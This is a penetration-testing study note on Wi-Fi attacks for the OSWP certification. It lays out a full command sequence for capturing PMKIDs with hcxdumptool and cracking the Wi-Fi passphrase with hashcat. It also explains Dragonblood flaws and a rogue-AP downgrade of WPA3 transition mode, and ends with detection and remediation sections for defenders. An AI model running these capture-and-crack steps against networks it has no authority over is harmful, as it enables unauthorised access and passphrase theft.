# WPA3 and PMKID Attacks

**Modern WPA attacks that move beyond capturing the classic 4-way handshake.** The **PMKID (RSN PMKID) attack** lets you grab crackable material from an AP *without any connected client*, and **WPA3-SAE (Dragonfly)** — along with the **Dragonblood** class of vulnerabilities — changes what is (and is not) practical against current networks. This is directly relevant to **OSWP** (the WiFi-focused Offensive Security cert) and is useful context for **OSCP-adjacent** engagements where wireless is in scope. It pairs with the legacy handshake workflow in [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md).

> **Status: UNTESTED in this vault.** Commands and flags are documented from tooling references (hcxdumptool/hcxtools, hashcat) and the Dragonblood research; validate flags against your installed tool versions (hcxdumptool syntax in particular changed significantly between v5, v6, and v6.3+).

---

## PMKID (Clientless) Attack

### Why it works

- In the WPA2 4-way handshake, the **PMKID** is an optional field the AP places in the **first EAPOL message (M1)** it sends. It is computed as:
  - `PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP_MAC || STA_MAC)`
  - The **PMK** is derived from the passphrase and the ESSID, so the PMKID is a direct offline oracle for the PSK.
- Because the PMKID is offered by the **AP itself**, you only need the AP to respond to an association request — **no connected client and no deauthentication are required**. This removes the biggest reliability problem of handshake capture (needing a client to be present and forced to reconnect).
- Not every AP populates the PMKID (it is tied to roaming features / 802.11r), so the attack does not always succeed — but when it does, it is faster and quieter than deauth-and-capture.

### Full command flow

- **Step 1 — Enable monitor mode:**

```bash
airmon-ng start wlan0
```

- **Step 2 — Capture PMKIDs with hcxdumptool** (modern v6.3+ syntax; `--enable_status=1` prints status, `-c` locks a channel set, output is a pcapng):

```bash
hcxdumptool -i wlan0mon -w pmkid.pcapng --enable_status=1
```

- Older/other builds used explicit filter flags (adjust to your version):

```bash
hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1 --filterlist_ap=target.txt --filtermode=2
```

- **Step 3 — Convert the capture to a hashcat 22000 file with hcxpcapngtool:**

```bash
hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng
```

- `hcxpcapngtool` extracts **both** PMKIDs and any full EAPOL handshakes it finds and writes them in the unified **22000** format. Lines beginning `WPA*01*` are PMKIDs; `WPA*02*` are EAPOL handshakes.

- **Step 4 — Crack with hashcat (mode 22000):**

```bash
hashcat -m 22000 pmkid.hc22000 /usr/share/wordlists/rockyou.txt
```

- Show cracked results / add rules or masks as needed:

```bash
hashcat -m 22000 pmkid.hc22000 --show
hashcat -m 22000 pmkid.hc22000 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

> `-m 22000` (WPA-PBKDF2-PMKID+EAPOL) is the modern unified mode that **replaces the legacy `-m 16800` (PMKID-only) and `-m 2500` (handshake-only)** modes. See Hashcat for mode/rule/mask usage.

---

## WPA3-SAE / Dragonfly and Dragonblood

### SAE handshake basics

- WPA3-Personal replaces the WPA2 PSK exchange with **SAE (Simultaneous Authentication of Equals)**, a variant of the **Dragonfly** password-authenticated key exchange (PAKE).
- SAE runs a **commit / confirm** exchange in which both sides prove knowledge of the password without ever transmitting anything an offline attacker can replay against a wordlist.
- The security property that matters: **SAE provides forward secrecy and resistance to offline dictionary attacks.** Even a full passive capture of the SAE exchange does **not** yield crackable material the way a WPA2 handshake or PMKID does — so the PMKID/handshake-then-hashcat workflow above **does not apply to a true WPA3-SAE association**.

### The Dragonblood class

Dragonblood (Vanhoef & Ronen, 2019) is a set of design and implementation flaws in WPA3-SAE / EAP-pwd:

- **CVE-2019-9494 — Cache-based side-channel:** the branch taken during the "hunting-and-pecking" password element derivation leaks information via cache-timing, enabling a **password-partitioning / offline dictionary** attack.
- **CVE-2019-9494 companion — Timing side-channel:** when MODP groups are used, the number of iterations in hunting-and-pecking depends on the password and client MAC, leaking timing information that can be combined offline to recover the password.
- **CVE-2019-9496 — SAE downgrade / reflection and related DoS:** flaws around the SAE state machine allowing downgrade and resource-exhaustion denial of service (the anti-clogging mechanism can itself be abused to overload an AP).
- (Related CVEs in the same disclosure cover EAP-pwd auth bypass and other implementation bugs.)

### Transition-mode downgrade

- **WPA3-Transition mode** advertises WPA3-SAE **and** WPA2-PSK on the **same SSID** so old clients can still connect.
- Because both use the **same passphrase**, an attacker can stand up a **rogue AP that only offers WPA2** for that SSID and let a victim negotiate down to WPA2 — then capture a **WPA2 4-way handshake / PMKID and crack it offline**, completely bypassing SAE's protections. This is the most practically useful WPA3 attack today. See [Fake-Access-Point(Evil-Twin-Attack)](../Wireless-MITM-and-Rogue-Access-Points/Fake-Access-Point(Evil-Twin-Attack).md).

### Why WPA3-Personal resists offline cracking (and the practical limits)

- Against a **correctly configured WPA3-only** network, the offline dictionary attack is **not available** — SAE's PAKE design defeats it, which is the whole point of WPA3.
- In practice, current real-world WPA3 attacks are mostly:
  - **Downgrade** (transition mode → WPA2), and
  - **Side-channel** (Dragonblood, requires proximity/measurement and unpatched implementations), and
  - **DoS** (SAE anti-clogging / deauth-style disruption).
- The clean "capture and crack the PSK offline" primitive that works so well against WPA2 **does not translate** to a patched, WPA3-only deployment. Treat WPA3-Personal cracking as *situational*, not routine.

---

## Evidence

- **Captured PMKID** — a line from the converted `.hc22000` file, e.g.:

```text
WPA*01*<pmkid>*<ap_mac>*<sta_mac>*<essid_hex>***
```

- **Cracked PSK** — hashcat `--show` output tying the hash line to the recovered passphrase:

```text
WPA*01*...:<ESSID>:<recovered_passphrase>
```

- For a WPA3 engagement, evidence is typically the **downgrade artifact** (a WPA2 handshake captured against a transition-mode SSID) rather than a direct SAE crack.

---

## Detection / Blue-Team

- **Deauthentication / disassociation floods** preceding a downgrade or handshake-capture attempt — with **PMF (802.11w)** enabled these frames are rejected, so a spike of *unprotected* deauths is itself a signal.
- **Rogue-AP / evil-twin signatures:** a second BSSID advertising a known SSID, unexpected BSSID↔SSID mappings, an SSID suddenly offered as **WPA2-only** when it should be WPA3, or signal-strength anomalies (attacker AP overpowering the real one).
- **hcxdumptool / association-flood fingerprints:** bursts of association requests to many BSSIDs, or association attempts sourced from non-existent clients, are characteristic of clientless PMKID harvesting.
- **WIDS/WIPS** (e.g. Kismet, commercial wireless IDS) to alert on rogue APs, deauth floods, SAE anti-clogging abuse, and PMF violations.

---

## Remediation

- **Deploy WPA3 in WPA3-only mode, not Transition mode**, once the client fleet supports it — this closes the WPA2 downgrade path.
- **Enable Protected Management Frames (PMF / 802.11w)** — required by WPA3 and available on WPA2; it blocks forged deauth/disassoc frames used to force reconnects and downgrades.
- **Use a long, high-entropy passphrase.** Even where an offline attack is possible (WPA2, or downgraded transition mode), passphrase strength is the deciding factor — see Password Cracking.
- **Prefer 802.1X / WPA-Enterprise (EAP)** with a RADIUS server for higher-value networks, removing the shared PSK entirely.
- **Patch client and AP firmware** to fix Dragonblood side-channels (updated SAE implementations use constant-time hash-to-curve / SAE-PT, e.g. the Hash-to-Element method in later specs).
- **Disable WPS** and unnecessary 802.11r/roaming features on APs that leak PMKIDs where they are not needed.

---

## Troubleshooting

| Symptom | Cause / Fix |
| --- | --- |
| `hcxdumptool` runs but no PMKID is ever captured | The AP does not populate the PMKID (not all do — it is tied to roaming / 802.11r). Fall back to a full 4-way-handshake capture, or target a different AP. |
| `hcxdumptool` rejects your flags (`--enable_status`, `--filtermode`, etc.) | Syntax changed significantly between v5, v6, and v6.3+. Check `hcxdumptool --help` for your installed version and adjust; recent builds removed several older filter flags. |
| `hcxdumptool` errors on the interface | Interface is not in monitor mode or you used the wrong name. Run `airmon-ng start wlan0` and pass the resulting `wlan0mon` (kill interfering processes with `airmon-ng check kill`). |
| `hcxpcapngtool` produces an empty `.hc22000` | The capture contained no PMKID or EAPOL frames. Re-capture; confirm the AP is in range and responding, and that association attempts actually reached it. |
| hashcat reports `No hashes loaded` | Wrong mode or a malformed 22000 line. Use `-m 22000`; verify the file has `WPA*01*` (PMKID) or `WPA*02*` (EAPOL) lines. |
| WPA3 target yields nothing crackable | A true WPA3-SAE association gives no offline oracle — this is expected. Look for a **transition-mode downgrade** to WPA2 instead (see [Fake-Access-Point(Evil-Twin-Attack)](../Wireless-MITM-and-Rogue-Access-Points/Fake-Access-Point(Evil-Twin-Attack).md)). |
| Deauth/downgrade attempts have no effect | The network enforces **PMF (802.11w)**, which rejects forged management frames. Forged deauth is not a viable primitive against a PMF-protected AP. |

> **Tip:** Always confirm which hcxtools version you are on before copying commands — a flag that "does not exist" is almost always a version mismatch, not a broken install.

---

## References

- Hashcat — mode **22000** (WPA-PBKDF2-PMKID+EAPOL), supersedes legacy 16800/2500: <https://hashcat.net/wiki/doku.php?id=hashcat>
- hcxdumptool / hcxtools (ZerBea) — PMKID capture and conversion: <https://github.com/ZerBea/hcxdumptool> and <https://github.com/ZerBea/hcxtools>
- Dragonblood — Vanhoef & Ronen, *"Dragonblood: Analyzing the Dragonfly Handshake of WPA3 and EAP-pwd"*: <https://wpa3.mathyvanhoef.com/>
- CVE-2019-9494 (SAE cache/timing side-channel), CVE-2019-9496 (SAE downgrade/DoS)

---

## Related
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — the classic 4-way-handshake capture-and-crack workflow this note extends
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — wireless auditing suite for monitor mode, capture, and handshake cracking
- Hashcat — GPU cracking of the 22000-format PMKID/EAPOL hashes
- [Fake-Access-Point(Evil-Twin-Attack)](../Wireless-MITM-and-Rogue-Access-Points/Fake-Access-Point(Evil-Twin-Attack).md) — rogue AP used to force a WPA3-Transition-mode downgrade to WPA2
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — forcing reconnects (WPA2) and the downgrade/DoS vector against WPA3
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — where WEP/WPA/WPA2/WPA3-SAE fit in the encryption landscape
- [Advanced WPA-TKIP & WPA3 Attacks](Readme.md) — parent module index
- [Wireless-Penetration-Testing](../Introduction-to-Wireless-Networks/Wireless-Penetration-Testing.md) — parent wireless testing module
- Password Cracking — wordlist/rule/mask strategy for the offline cracking step
